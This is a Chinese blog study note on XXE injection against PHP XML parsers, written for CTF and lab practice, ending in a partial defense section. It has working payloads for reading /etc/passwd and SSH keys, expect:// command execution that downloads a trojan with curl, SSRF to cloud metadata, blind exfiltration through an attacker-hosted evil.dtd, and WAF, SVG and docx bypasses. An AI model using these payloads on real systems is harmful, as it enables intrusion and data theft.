---
title: XXE 外部实体注入学习笔记
categories:
  - 2026极客
  - Web
tags:
  - XXE
  - XML
  - DTD
  - 伪协议
description: web 知识笔记
abbrlink: 9f494532
date: 2026-12-31 14:20:00
---

<!-- more -->

- XXE（XML External Entity Injection，XML 外部实体注入）：XML 解析器解析可控 XML 时，处理了 DTD 中定义的外部实体，把外部文件或 URL 的内容读入文档
- 本质：`DOCTYPE` 里的外部实体声明，加上正文里的实体引用，让解析器替我们读文件或发起请求
- 触发需要三个条件同时成立：
  - 输入可控：请求体、上传文件或某个参数能控制 XML 内容
  - 解析器允许：后端用 XML 解析器解析，且没有禁用 DTD / 外部实体
  - 实体被引用：内容被回显，或者触发带外请求

## 1. XML 基础

### 1.1 XML 与 HTML 的区别

| 对比项 | XML | HTML |
| --- | --- | --- |
| 设计目的 | 描述、传输和存储结构化数据，标签由使用者自定义 | 描述网页结构，标签和语义由 HTML 规范定义，由浏览器渲染 |
| 语法要求 | 必须是格式良好的（well-formed）XML 文档，语法错误会导致解析失败 | 浏览器容错解析，遇到错误会自动纠正或忽略 |
| 标签闭合 | 所有标签必须闭合，空元素用自闭合写法（如 `<br/>`） | 部分标签可省略结束标签（如 `<p>`、`<li>`），空元素只写开始标签（如 `<img>`、`<br>`） |
| 嵌套 | 必须严格正确嵌套 | 规范要求正确嵌套，浏览器遇到嵌套错误会容错修复 |
| 大小写 | 标签名、属性名区分大小写 | 标签名、属性名不区分大小写 |
| 根元素 | 必须有且只有一个根元素 | 最终 DOM 只有一个 `html` 根元素；源码中的 `html`/`head`/`body` 可省略，由解析器补齐 |
| 文本空白 | 文本节点中的空白原样保留，由应用决定如何处理 | 渲染时连续空白通常折叠成一个空格（`<pre>` 等元素除外） |
| 开头声明 | XML 声明 `<?xml version="1.0"?>` 可选，省略时默认按 UTF-8 解析 | 通常写 `<!DOCTYPE html>` 触发标准模式，不写会进入怪异模式 |
| 属性值 | 必须使用单引号或双引号 | 可以使用引号；值中不含空格等特殊字符时可省略引号 |
| 自定义标签 | 标签名可任意自定义 | 标签由规范预定义，自定义元素需遵循 Web Components 规范 |

### 1.2 一个合法的 XML 文档

```xml
<?xml version="1.0" encoding="utf-8"?>
<root>
  <man>
    <name>XXX</name>
    <age>20</age>
  </man>
  <man>
    <name>YYY</name>
    <age>21</age>
  </man>
</root>
```

- XML 声明 `<?xml version="1.0" encoding="utf-8"?>` 通常放第一行；`version` 必填，`encoding` 默认 UTF-8，`standalone` 可选
- 一个根元素包含其他所有元素；元素可嵌套，也可以带属性，如 `<user id="1">admin</user>`
- 文本里不能直接出现 `<` 和 `&`：`<` 写成 `&lt;`，`&` 写成 `&amp;`，或者整段放进 `<![CDATA[...]]>`
- 注释 `<!-- 注释 -->`；处理指令 `<?target data?>`；`<?xml ...?>` 是 XML 声明，必须位于文档最开头
- 合法 XML 不要求缩进和换行，解析器只看结构

### 1.3 实体引用与字符引用

- XML 预定义实体 5 个：`&lt;` = `<`、`&gt;` = `>`、`&amp;` = `&`、`&quot;` = `"`、`&apos;` = `'`
- 字符引用：十进制 `&#169;` 是 `©`，十六进制 `&#xA9;` 也是 `©`；`&#37;` 和 `&#x25;` 都是 `%`
- XML 正文出现 `&name;` 时，解析器会查 DTD 里的实体声明并替换成实体内容
- XXE 就是把这套替换机制用在外部资源上：实体内容不是写死的，而是从 `file://`、`http://` 等地址读取

### 1.4 XML 的提交方式

- 常见请求：`POST` + `Content-Type: application/xml`（或 `text/xml`），请求体直接是一段 XML 字符串
- PHP 用 `file_get_contents('php://input')` 读原始请求体；`php://input` 是读取请求体的流包装器，不是文件路径
- 后端把 XML 解析成对象或 DOM 后取字段参与业务（登录、查询、展示），字段被回显就可能把实体内容带出来

## 2. PHP 解析 XML

### 2.1 DOMDocument：加载字符串

```php
<?php
$doc = new DOMDocument();
$str = '<?xml version="1.0" encoding="utf-8"?>
<root>
  <man>
    <name>XXX</name>
    <age>20</age>
  </man>
  <man>
    <name>YYY</name>
    <age>21</age>
  </man>
</root>';
$doc->loadXML($str);
print_r($doc->saveXML());
```

- `new DOMDocument()` 先实例化对象
- `loadXML($str)` 解析 XML 字符串，XML 不合法时返回 false 并产生警告
- `saveXML()` 把 DOM 重新输出为 XML 字符串；`save('1.xml')` 把 DOM 写入文件

### 2.2 DOMDocument：加载文件并按标签取值

```php
<?php
$doc = new DOMDocument();
$doc->load("1.xml");
// print_r($doc->saveXML());
echo $doc->getElementsByTagName('name')->item(0)->nodeValue;
```

- `load("1.xml")` 直接按文件路径/URL 加载；输入是字符串时用 `loadXML()`
- `getElementsByTagName('name')` 取所有名为 `name` 的节点
- `item(0)` 取第 0 个节点，也就是第一个 `name`（XXX）；`item(1)` 才是 YYY
- `nodeValue` 取节点文本

### 2.3 SimpleXML 与 DOM 混合

```php
<?php
$xml = simplexml_load_file("1.xml");
echo $xml->man[0]->name;
```

- `simplexml_load_file()` / `simplexml_load_string()` 返回 `SimpleXMLElement` 对象
- 不是数组，但支持属性方式 `->man` 和下标 `[0]` 访问；`var_dump` 看到的是对象结构

```php
<?php
$doc = new DOMDocument();
$xml = file_get_contents("1.xml");
$doc->loadXML($xml);
$creds = simplexml_import_dom($doc);
echo $creds->man[0]->name;
```

- `file_get_contents("1.xml")` 把文件读成字符串 `$xml`
- `loadXML($xml)` 解析字符串
- `simplexml_import_dom($doc)` 把 DOM 对象转成 SimpleXML 对象，之后可用 `->man[0]->name` 取值
- 几种写法是同一份 XML 的不同读法，区别在 API 和底层解析选项

### 2.4 漏洞代码里常见的解析写法

```php
<?php
error_reporting(0);
libxml_disable_entity_loader(false);
$xml = file_get_contents('php://input');
if (isset($xml)) {
    $dom = new DOMDocument();
    $dom->loadXML($xml, LIBXML_NOENT | LIBXML_DTDLOAD);
    $creds = simplexml_import_dom($dom);
    $benben = $creds->admin;
    echo $benben;
}
highlight_file(__FILE__);
```

- `error_reporting(0)` 关闭报错显示
- `libxml_disable_entity_loader(false)` 允许加载外部实体（PHP < 8.0 的开关；PHP 8.0 起已弃用）
- `file_get_contents('php://input')` 读 POST 的原始 XML
- `loadXML($xml, LIBXML_NOENT | LIBXML_DTDLOAD)` 是触发关键：
  - `LIBXML_NOENT`：替换实体（entity substitution）
  - `LIBXML_DTDLOAD`：加载外部 DTD 子集
- `$creds->admin` 取 `<admin>` 节点文本并 `echo`；payload 把 `&ben;` 放进 `<admin>` 就能带出文件内容
- `highlight_file(__FILE__)` 高亮输出当前页面源码；响应里 passwd 内容和源码会一起出现
- PHP 8.0+ 的 libxml2 默认不加载外部实体，但业务显式传 `LIBXML_NOENT | LIBXML_DTDLOAD` 仍可能触发，不能只凭 PHP 版本判断

## 3. DTD 与实体体系

### 3.1 DTD 声明

- DTD = Document Type Definition（文档类型定义）：定义 XML 能用的元素、结构、属性和实体
- 可以在文档内部声明，也可以作为外部文件引用：

```xml
<!DOCTYPE root>
<!DOCTYPE root [ <!ELEMENT root (#PCDATA)> ]>
<!DOCTYPE root SYSTEM "http://ATTACKER/evil.dtd">
<!DOCTYPE root PUBLIC "-//W3C//DTD XHTML 1.0 Strict//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-strict.dtd">
<!DOCTYPE root SYSTEM "1.dtd" [ <!ENTITY a "b"> ]>
```

- 内部 DTD（内部子集）：`<!DOCTYPE root [ ... ]>` 方括号里的内容
- 外部 DTD（外部子集）：`SYSTEM "URI"` 或 `PUBLIC "公共标识" "系统标识"` 指向外部文件
- 常见声明：
  - `<!ELEMENT 元素名 内容模型>`：`#PCDATA` 文本、`(name, age)` 顺序、`(a|b)` 二选一、`* + ?` 数量
  - `<!ATTLIST 元素名 属性名 类型 默认值>`
  - `<!ENTITY ...>` 实体
  - `<!NOTATION ...>` 记法（非 XML 数据格式声明）
- DTD 引用不该引用的资源（如 `SYSTEM "file:///etc/passwd"`）并在文档中被引用，就可能形成任意文件读取

### 3.2 实体分类：两个维度，不是三个并列类型

| 维度 | 类型 | 写法 | 引用方式 | 使用位置 |
| --- | --- | --- | --- | --- |
| 调用方式 | 普通/命名实体 | `<!ENTITY name "值">` | `&name;` | XML 正文 |
| 调用方式 | 参数实体 | `<!ENTITY % name "值">` | `%name;` | DTD 内部 |
| 内容来源 | 内部实体 | 值直接写死 | 同上 | 同上 |
| 内容来源 | 外部实体 | 加 `SYSTEM "URI"` 或 `PUBLIC` | 同上 | 从外部读取文件/URL |

交叉组合得到四种写法：

```xml
<!-- 普通 + 内部 -->
<!ENTITY a "hello">
<!-- 普通 + 外部 -->
<!ENTITY a SYSTEM "file:///etc/passwd">
<!-- 参数 + 内部 -->
<!ENTITY % a "name, street">
<!-- 参数 + 外部 -->
<!ENTITY % a SYSTEM "http://ATTACKER/x.dtd">
```

- `SYSTEM` 不是实体类型，只是"内容从外部 URI 加载"的关键字
- `<!ENTITY a SYSTEM "...">` 是普通外部实体，`<!ENTITY % a SYSTEM "...">` 是参数外部实体
- 记忆：普通实体 `&x;` 是给 XML 正文用的变量；参数实体 `%x;` 是给 DTD 内部用的变量；`SYSTEM` 说明值不写死；`SYSTEM` + `%` 是盲注带外的关键组合

### 3.3 普通实体与字符实体

```xml
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE author [
    <!ELEMENT author (#PCDATA)>
    <!ENTITY writer "benben">
    <!ENTITY copyright "&#169;">
]>
<author>&writer;&copyright;</author>
```

- `<!ELEMENT author (#PCDATA)>` 规定 `author` 里是纯文本
- `writer` 是普通内部实体，值为 `benben`；`copyright` 用字符引用 `&#169;` 定义成 `©`
- 正文 `&writer;&copyright;` 展开为 `benben©`

实体嵌套：在另一个实体值里引用普通实体：

```xml
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE author [
    <!ELEMENT author (#PCDATA)>
    <!ENTITY writer "benben">
    <!ENTITY copyright "&writer;&#169;">
]>
<author>&copyright;</author>
```

- 展开过程：`&copyright;` → `&writer;&#169;` → `benben©`
- 普通实体在 XML 正文用 `&名;` 引用，也可在另一个实体值里引用；实体不能循环引用
- 用途：复用重复文本、表示特殊字符和 Unicode 字符；在 XXE 里用外部实体把文件内容填到这些位置

### 3.4 参数实体与 DTD 复用

```xml
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE author [
    <!ENTITY % area "name, street, pincode, city">
    <!ELEMENT residence (%area;)>
    <!ELEMENT apartment (%area;)>
    <!ELEMENT office (%area;)>
    <!ELEMENT shop (%area;)>
]>
<author>
    <residence><name></name></residence>
</author>
```

- 意图：把重复的元素列表定义成参数实体 `area`，在多个 `<!ELEMENT>` 里用 `%area;` 复用
- **但这段写法放进内部子集，libxml2 实测解析失败**（报 `ContentDecl : Name or '(' expected`）：XML 规范不允许内部子集的标记声明内部出现参数实体引用
- 改成外部 DTD 才可用，例如 `author.dtd`：

```xml
<!ENTITY % area "name, street, pincode, city">
<!ELEMENT residence (%area;)>
<!ELEMENT apartment (%area;)>
<!ELEMENT office (%area;)>
<!ELEMENT shop (%area;)>
```

```xml
<!DOCTYPE author SYSTEM "author.dtd">
<author>
  <residence><name>a</name><street>b</street><pincode>c</pincode><city>d</city></residence>
</author>
```

- 结论：参数实体用于复用，在外部 DTD 里才能用在标记声明内部
- 内部子集里 `%name;` 只能写在**标记声明之间**，例如 `<!ENTITY % remote SYSTEM "..."> %remote;`；不能写在 `<!ENTITY ...>`、`<!ELEMENT ...>` 等声明内部

| 位置 | 标记声明之间写 `%x;` | 标记声明内部写 `%x;` |
| --- | --- | --- |
| 内部子集 `[ ... ]` | 允许 | 禁止，libxml2 报 `PEReferences forbidden in internal subset` 或解析失败 |
| 外部 DTD 文件 | 允许 | 允许 |

- 这条规则是盲 XXE 必须借助外部 DTD 的根本原因
- 参数实体引用只在 DTD 内生效，XML 正文写 `%x;` 不会被当作引用；参数实体内容按 DTD 片段解析，所以外部参数实体的文件必须是合法 DTD

### 3.5 外部实体

- 语法：`<!ENTITY 名 SYSTEM "URI">`（普通外部实体）、`<!ENTITY % 名 SYSTEM "URI">`（参数外部实体）、`PUBLIC "公共标识" "系统标识"`
- `SYSTEM` 支持的协议取决于解析器和语言：PHP libxml2 常见 `file://`、`http://`、`https://`、`ftp://` 以及 PHP 流包装器 `php://filter`、`expect://`；Java 还有 `netdoc://`、`jar://` 等
- 外部**普通实体**的内容会被当作 XML 片段放进文档；内容不是合法 XML（有 `<`、`&` 或 PHP 源码）时可能报错或被截断，所以读源码要 base64
- 外部**参数实体**的内容被当作 DTD 标记解析，常用来加载远程 DTD

## 4. 有回显 XXE：直接读文件

### 4.1 基本 payload

```xml
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE root [
  <!ENTITY ben SYSTEM "file:///etc/passwd">
]>
<root>
  <admin>&ben;</admin>
</root>
```

HTTP 请求示例：

```http
POST /xxe01/xxe01/class06.php HTTP/1.1
Host: 172.19.1.110
Content-Type: application/xml; charset=utf-8

<!DOCTYPE root [<!ENTITY ben SYSTEM "file:///etc/passwd">]>
<root>
  <admin>&ben;</admin>
</root>
```

- 根元素名任意（`root`、`dazhuang` 都可以），但按 XML 规范 `DOCTYPE` 名称应与根元素一致（有效性约束）
- libxml2 的非验证解析对名称不一致比较宽容；严格校验会报错，自己写 payload 时保持一致更稳
- `<!ENTITY ben SYSTEM "file:///etc/passwd">` 定义普通外部实体 `ben`
- `<admin>&ben;</admin>` 引用实体，解析器读取 `/etc/passwd` 并把内容填进 `<admin>`
- 后端 `$creds->admin` 再 `echo`，页面回显 passwd
- 响应里往往还带出后端源码（因为 `highlight_file(__FILE__)`）

### 4.2 触发流程

1. 客户端把 XML 提交到 PHP 页面
2. 解析器读到 `DOCTYPE` 里的 DTD 声明
3. 解析到 `&ben;`，按 `SYSTEM` 的 `file:///etc/passwd` 读取文件
4. 文件内容替换 `&ben;`，进入 `<admin>` 节点
5. 后端输出 `<admin>` 节点的值，内容回显到响应

- 链路概括：XML 语句 → DTD 声明 → 外部实体 → `&ben;` → `file:///etc/passwd` → Web 服务器读取 → 内容回显
- 实体要放在后端会输出或使用的节点里：后端只取 `<username>` 就放 `<username>&xxe;</username>`，否则读到了也不会回显

### 4.3 读 PHP 源码：php://filter

- 先尝试 `file:///etc/passwd` 确认能读文件；读 PHP 源码、配置、二进制文件时，直接 `file://` 有两个问题：
  - libxml2 只按文件读取原文，不会交给 PHP 引擎执行
  - 源码里的 `<?php ... ?>` 会被 XML 解析器当成处理指令（PI），`<`、`>`、`&` 还会破坏 XML 结构，结果回显为空或解析报错
- 用 `php://filter` 的 base64 过滤器，把文件内容编码成只含 `A-Za-z0-9+/=` 的字符串：

```xml
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "php://filter/read=convert.base64-encode/resource=/var/www/html/config.php">
]>
<root>&xxe;</root>
```

- 也可显式写 `resource=file:///etc/passwd`，例如 `php://filter/read=convert.base64-encode/resource=file:///etc/passwd`（本地 PHP 8.3 验证可读）
- 响应里的 base64 解码：

```bash
echo 'PD9waHAg...' | base64 -d
```

- 也可以在 Burp 里选中 base64 → Decoder → Base64 decode，或用 CyberChef 的 From Base64
- 非 PHP 文件（`/etc/passwd`、`hosts`）不含 XML 特殊字符，可以直接读；PHP 源码、二进制文件用 `php://filter` 更稳

### 4.4 expect:// 命令执行

- `expect://` 是 PHP 的 expect 扩展提供的流包装器；不是默认安装的扩展，只有装了 expect 扩展的环境才可能用
- 基础用法：`<!ENTITY xxe SYSTEM "expect://id">`，命令输出会作为实体内容进入 XML
- 命令里空格、双引号、`|`、`{}`、`\`、`<>`、`:` 等字符容易让 URI 非法，PHP 报错类似：

```text
DOMDocument::loadXML(): Invalid URI: expect://echo BLAH in Entity, line: 40
```

- 用 `$IFS` 替代空格（shell 的字段分隔符，默认包含空格、Tab、换行）：

```xml
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "expect://cat$IFS/etc/passwd">
]>
<root>&xxe;</root>
```

- 需要下载文件或木马时用 `curl -O`：去掉 `http://` 由 curl 自动补默认协议，链接用单引号包裹：

```xml
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "expect://curl$IFS-O$IFS'10.1.1.1/eval'">
]>
```

- 等价于在目标机器执行 `curl -O 10.1.1.1/eval`，把 `eval` 下载到当前目录
- 思路链：拿到命令执行 → 用 curl 下载木马/一句话 → 连接或再次触发执行
- `expect://` 属于 CTF 特定环境技巧；生产环境通常没装 expect，优先尝试其他链路

### 4.5 HTTP 外部实体打 SSRF

- `SYSTEM` 支持 `http://` / `https://` 时，可让服务器主动请求内网地址，效果类似 SSRF
- 示例请求把实体指向内网 HTTP 服务：

```http
POST /xxe03/dologin.php HTTP/1.1
Host: 172.19.1.110
Content-Type: application/xml; charset=utf-8

<!DOCTYPE user [<!ENTITY ben SYSTEM "http://10.1.2.3">]>
<user>
  <username>&ben;</username>
  <password>admin</password>
</user>
```

- `&ben;` 被替换成 `http://10.1.2.3` 的响应内容，放进 `<username>`
- 后端把它当作用户名参与逻辑，响应出现 `preg_match_all(): Unknown modifier 'g'` 警告（取回的 HTML 被当正则模式），并泄露内网页面文字：`请输入要执行的命令，例如：http://ip/?cmd=ls`
- 说明 XXE 同时能构成 SSRF：探测内网服务、访问云元数据（如 `http://169.254.169.254/latest/meta-data/`）、读取内网 Web 页面
- 限制：实体内容要按 XML 解析，目标返回非良构 HTML 时可能解析失败；但请求已经发出，仍然可以当盲 SSRF 用

## 5. 无回显 XXE（Blind XXE）

### 5.1 用 DNSLog 确认漏洞

- 页面不回显实体内容时，先确认"服务器会不会解析外部实体、能不能出网"
- 把外部实体指向 DNSLog / Burp Collaborator 的域名：

```xml
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE root [
  <!ENTITY % file SYSTEM "http://gj3m16jagyo1hn7hgo699j06rch06.burpcollaborator.net">
  %file;
]>
<root/>
```

- `%file` 是参数外部实体，`%file;` 触发解析器加载该 URL
- 解析器会先做 DNS 查询，再做 HTTP 请求；DNSLog 平台记录到查询，就说明服务器解析了外部实体，存在 XXE
- 没有 DNS 平台时，把地址换成自己的监听地址 `http://ATTACKER:7777/`，看监听端有没有收到请求
- 这里 `%file;` 位于 DTD 标记之间，属于内部子集允许的引用位置

### 5.2 为什么直接拼 `%file;` 不行

- 想一步把文件内容拼进 URL，容易写成：

```xml
<!DOCTYPE test [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % send SYSTEM "http://ATTACKER/%file;">
  %send;
]>
```

- 失败原因：内部子集里，`<!ENTITY % send SYSTEM "...%file;...">` 的声明内部出现了参数实体引用 `%file;`
- libxml2 报错 `PEReferences forbidden in internal subset`；问题是 XML 规范禁止，不是 URL 或路径写错
- 另外 `/etc/passwd` 含换行，直接拼进 URL 会破坏请求；PHP 源码含 `<`、`&` 也不行

### 5.3 外部 DTD 带外：完整 payload

- 解法分两层：请求体只加载远程 DTD；真正的实体定义和带外请求放到外部 DTD
- 攻击者服务器上的 `evil.dtd`：

```xml
<!ENTITY % file SYSTEM "php://filter/read=convert.base64-encode/resource=file:///etc/passwd">
<!ENTITY % int "<!ENTITY &#37; send SYSTEM 'http://ATTACKER:7777/?p=%file;'>">
%int;
%send;
```

- 发送给靶机的 XML：

```xml
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE root [
  <!ENTITY % dazhuang SYSTEM "http://ATTACKER/evil.dtd">
  %dazhuang;
]>
<root/>
```

执行顺序：

1. 主请求的 `%dazhuang;` 让解析器下载 `http://ATTACKER/evil.dtd`
2. `file` 参数实体用 `php://filter` 把 `/etc/passwd` 读成 base64；base64 不含换行、`%`、`&`、`<`，不会破坏 DTD 和 URL
3. `int` 的值里用 `&#37;` 而不直接写 `%`：声明 `int` 时它只是普通字符引用，不会触发参数实体解析
4. `%int;` 展开后生成新声明 `<!ENTITY % send SYSTEM 'http://ATTACKER:7777/?p=...base64...'>`；外部 DTD 允许声明内部引用 `%file;`，base64 被填进 URL
5. `%send;` 触发解析器请求 `http://ATTACKER:7777/?p=...`，base64 出现在请求日志里

- 为什么用 `&#37;`：如果 `int` 的值里直接写 `%`，解析器在解析 `int` 声明时就会把它当成参数实体引用的开头；这里想写的是"稍后生成的新声明里的 `%`"，所以用字符引用延迟到展开时才变成 `%`
- 为什么用外部 DTD：外部子集的标记声明内部允许参数实体引用，内部子集禁止（见 3.4）
- `%file;` 在声明中的展开结果可在本地用 `saveXML()` 看到：`<!ENTITY % send SYSTEM "http://.../?p=...">` 已被替换成实际 base64

### 5.4 起监听与解码

- 在攻击者机器准备 `evil.dtd`，分别托管 DTD 和接收带外请求：

```bash
# 托管 evil.dtd（8000 端口）
python3 -m http.server 8000

# 接收带外请求（也可以直接用上面 http.server 看访问日志）
nc -lvnp 7777
```

- 靶机请求后监听端看到：

```text
GET /?p=cm9vdDp4OjA6MDpyb290Oi9yb290Oi9iaW4vYmFzaDo= HTTP/1.1
```

- 取出 `p` 参数做 base64 解码：

```bash
echo 'cm9vdDp4OjA6MDpyb290Oi9yb290Oi9iaW4vYmFzaDo=' | base64 -d
```

- 如果日志里的 base64 含空格而不是 `+`，是 URL 解码把 `+` 变成空格，先把空格替换回 `+` 再解码
- 文件很大时 URL 会超长（HTTP 414/400 或解析器长度限制），优先读小文件（`/etc/passwd`、`/etc/hostname`、flag、配置），或改用 FTP 等外带方式

### 5.5 常见排查

| 现象 | 可能原因 |
| --- | --- |
| 靶机完全没来请求 evil.dtd | 出网被禁 / 后端没加载外部 DTD / URL 写错 / 防火墙只放行特定端口 |
| 请求了 evil.dtd，监听端没收到 `?p=` | 少了 `%int;` 或 `%send;`；`&#37;` 写成了 `%`；`file` 路径不对 |
| 收到请求但 `p` 为空 | `resource=` 路径不存在或没权限；`php://filter` 拼写错误 |
| DNSLog 有记录但监听端没收到 HTTP | 只能证明存在 XXE，或出网只放 DNS 没放 HTTP |
| 回显为空但 DNSLog 有记录 | 页面不回显内容，需要外部 DTD 带外 |

## 6. 绕过与替代路径

### 6.1 外部 DTD 隐藏关键字

- WAF 只检查请求体里的 `file://` 关键字时，把真正的实体声明放到远程 DTD，请求体只留 `http://ATTACKER/1.dtd`
- 攻击者服务器上的 `1.dtd`：

```xml
<!ENTITY ben SYSTEM "file:///etc/passwd">
```

- 发送给靶机的 XML：

```xml
<!DOCTYPE root [
  <!ENTITY % dazhuang SYSTEM "http://ATTACKER/1.dtd">
  %dazhuang;
]>
<root>
  <admin>&ben;</admin>
</root>
```

- 流程：提交 XML → `%dazhuang;` 到攻击者服务器下载 `1.dtd`（类似 SSRF 跳转）→ 外部 DTD 里定义 `ben` 读取 `/etc/passwd` → 正文 `&ben;` 回显
- 请求体里看不到 `file://`，可绕过只做字面量匹配的 WAF
- 外部 DTD 定义的普通外部实体，XML 正文可以直接 `&ben;` 引用（本地 PHP 8.3 验证可用）

### 6.2 XInclude：外部实体被禁用时的替代

- 后端设了 `libxml_disable_entity_loader(true)`、过滤 `DOCTYPE` 或不解析外部实体，但仍在处理 XML 时，可以尝试 XInclude
- XInclude 是 W3C 的 XML 包含机制，不依赖 DTD 和实体，用带命名空间的元素把另一个文件/URL 的内容包含进来
- 请求示例：

```http
POST /xxe07/xxe07/deLogin.php HTTP/1.1
Host: 172.19.1.107
Content-Type: application/xml; charset=utf-8

<root xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include href="/etc/passwd" parse="text"/>
</root>
```

- 响应里 `<root>` 的位置会嵌入 `/etc/passwd` 的内容
- 语法要点：
  - `xmlns:xi="http://www.w3.org/2001/XInclude"` 前缀声明必须有，URI 固定
  - `href` 填被包含文件的路径或 URL：绝对路径 `/etc/passwd`、`file:///etc/passwd`、`http://...` 都可以
  - `parse="text"` 表示按纯文本包含；默认 `parse="xml"` 会当 XML 解析，`/etc/passwd` 不加 `parse="text"` 会报错
- 和普通 XXE 的区别：不需要 `DOCTYPE` 和 `ENTITY`，所以 `DOCTYPE` 过滤拦不住；但需要后端实际处理 XInclude：
  - PHP 的 `DOMDocument::loadXML()` 不会自动处理，需要代码调用 `$dom->xinclude()`
  - Java 的 XInclude 由 `DocumentBuilderFactory.setXIncludeAware` 控制（需确认解析器实际关闭/开启了它）
  - Python lxml 需要调用 `tree.xinclude()`
- 靶场响应能读出 passwd，说明后端调用了 XInclude 处理

### 6.3 SVG 上传 XXE

- SVG 本质是 XML（MIME `image/svg+xml`，扩展名 `.svg`）；上传点允许 SVG，且后端用 XML 解析器解析/渲染/转码时，就能触发 XXE
- 完整 SVG XXE：

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:flag.txt">
]>
<svg width="500px" height="100px"
     xmlns="http://www.w3.org/2000/svg"
     xmlns:xlink="http://www.w3.org/1999/xlink"
     version="1.1">
  <text font-family="Verdana" font-size="16" x="10" y="40">&xxe;</text>
</svg>
```

逐段说明：

- `<?xml version="1.0" standalone="yes"?>`：XML 声明；`standalone="yes"` 只表示不依赖外部 DTD 子集，不是安全开关，也不阻止 `SYSTEM` 外部实体加载（本地验证仍会读文件）
- `<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:flag.txt"> ]>`：根元素 `svg`；定义外部实体 `xxe`，用 `file:` 读 `flag.txt`
- `file:flag.txt` 是相对路径，按解析器的基准 URI 解析；实战写绝对路径，如 `file:///flag`、`file:///var/www/html/flag.txt`
- `<svg width="500px" height="100px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1">`：画布大小、SVG 命名空间、xlink 命名空间、SVG 版本
- `<text font-family="Verdana" font-size="16" x="10" y="40">&xxe;</text>`：`<text>` 文字元素，`x`/`y` 是坐标；`&xxe;` 展开为 `flag.txt` 内容，作为文字画在画布上

为什么走 SVG：

- 上传点只允许图片时，SVG 的 MIME 是 `image/svg+xml`，常被放进图片白名单；只检查扩展名时更直接，传 `.svg`
- 后端做头像裁剪、图片预览、SVG 转 PNG/PDF 时，若用 XML 解析器解析 SVG（PHP DOMDocument、Python lxml、Java 等），`DOCTYPE` 和外部实体可能生效
- 结果形态：
  - 直接回显 SVG 内容 → 响应里看到 flag 文本
  - 把 SVG 转成 PNG/PDF 回显 → flag 渲染在图上
  - 只触发解析不返回内容 → 用 DNSLog / 外部 DTD 做盲 XXE
- 和普通 XXE 的区别只是载体：把同样的 XML 伪装成 `.svg` 从上传入口进入；本质仍是 `DOCTYPE + ENTITY SYSTEM` + `&xxe;` 引用 + 后端允许外部实体

### 6.4 Office 文档（docx/xlsx/pptx）

- Office Open XML 本质是 zip + 多个 XML（`[Content_Types].xml`、`word/document.xml`、`docProps/core.xml` 等）
- 把正常 docx 解压，在目标 XML 的声明后插入 `DOCTYPE` 和外部实体，在文本节点引用 `&xxe;`，重新压缩上传
- 后端用 XML 解析器读文档属性或正文时触发 XXE；站内《简历处理系统》就是 docx 属性解析（`docProps/core.xml`）读文件的例子
- 同类入口还有 XML 配置文件、RSS/Atom、SOAP/XML-RPC/SAML 接口

## 7. 协议与利用点速查

### 7.1 可用协议与包装器

| 协议/包装器 | 作用 | 说明 |
| --- | --- | --- |
| `file://` | 读本地文件 | `file:///etc/passwd`；PHP 下按原文读取，不会执行 PHP |
| `http://` `https://` | SSRF、加载远程 DTD、带外 | 探测内网、访问云元数据、拉取 evil.dtd |
| `ftp://` | 带外数据 | 把文件内容拼进 FTP 路径，从 FTP 日志读取；Java 场景常见，PHP 取决于 libxml 编译 |
| `php://filter` | base64 编码读文件 | 读 PHP 源码/二进制；`convert.base64-encode` + `resource=` |
| `expect://` | 命令执行 | 需 expect 扩展；空格用 `$IFS` 等绕过 |
| `php://input` | 读请求体 | 不是读文件，常见于后端源码 |
| `netdoc://` `jar://` `gopher://` | Java 等环境的变体 | 视解析器支持；netdoc 可探测/读文件，gopher 可构造内网请求 |

- 具体能用哪些取决于语言、libxml2 版本、PHP 扩展和编译选项，实测为准
- file URI 写法：`file:///etc/passwd`（三个斜杠：协议 + 空主机 + 绝对路径）；`file://localhost/etc/passwd` 也常见

### 7.2 常见读取目标

| 系统 | 路径 | 用途 |
| --- | --- | --- |
| Linux | `/etc/passwd` | 确认用户、回显验证 |
| Linux | `/etc/shadow` | 需 root 权限 |
| Linux | `/etc/hosts`、`/etc/hostname` | 内网信息 |
| Linux | `/proc/self/environ`、`/proc/self/cmdline` | 环境变量、启动参数 |
| Linux | `/proc/net/arp` | 内网 ARP 表 |
| Linux | `/var/www/html/...`、`/etc/nginx/...` | Web 源码/配置（PHP 用 filter） |
| Linux | `/root/.ssh/id_rsa`、`/home/*/.ssh/id_rsa` | SSH 私钥 |
| Windows | `C:/Windows/win.ini` | 回显验证 |
| Windows | `C:/Windows/System32/drivers/etc/hosts` | hosts |
| Windows | `C:/inetpub/wwwroot/web.config` | IIS 配置 |

- flag 常在 `/flag`、`/flag.txt`、网站根目录或环境变量；读到凭据、源码后可继续登录、找内网入口或 RCE

## 8. 防御与修复

### 8.1 原则

- 根因是"解析不可信 XML 时允许了 DTD / 外部实体 / 外部 DTD"，修复要在解析器配置层面关闭，不是只过滤字符串
- 不需要 DTD 时关闭 DTD 处理、外部实体、外部参数实体、实体展开和 XInclude
- 能改用 JSON 就改用 JSON；必须 XML 时做严格 schema 校验
- 不回显解析报错（关闭 `display_errors`，统一错误页）
- 文件上传校验真实类型；SVG 不要直接交给普通 XML 解析器，必要时重编码；docx/xlsx 内 XML 用安全解析配置
- 不要把"过滤 `<!DOCTYPE` / `SYSTEM`"当唯一防线：XInclude、编码、外部 DTD 都可能绕过

### 8.2 PHP

```php
<?php
// 解析不可信 XML 前：安装外部实体解析器，所有外部资源一律拒绝
libxml_set_external_entity_loader(function () {
    return null;
});

// 不要传 LIBXML_NOENT / LIBXML_DTDLOAD / LIBXML_DTDVALID
$dom = new DOMDocument();
